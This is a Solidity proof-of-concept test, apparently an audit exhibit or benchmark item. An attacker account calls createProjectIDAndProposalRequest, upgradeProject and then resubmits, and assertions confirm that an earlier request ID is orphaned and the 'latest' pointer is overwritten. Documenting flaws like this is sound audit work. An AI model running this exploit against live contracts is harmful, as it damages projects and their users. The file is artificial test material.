// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 projA = keccak256("projectA");
        bytes32 projB = keccak256("projectB");

        vm.startPrank(attacker);
        bytes32 reqA1 = blueprint.createProjectIDAndProposalRequest(projA, "paramA1", "urlA1");
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projB, "paramB1", "urlB1");
        // Attempt re-submission for project A
        blueprint.upgradeProject(projA);
        bytes32 reqA2 = blueprint.createProjectIDAndProposalRequest(projA, "paramA2", "urlA2");
        vm.stopPrank();

        // Harmful outcome: reqA1 is orphaned, latest points to reqA2
        assertTrue(reqA2 != reqA1, "requestID not regenerated");
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqA2, "latest not overwritten");
    }
}
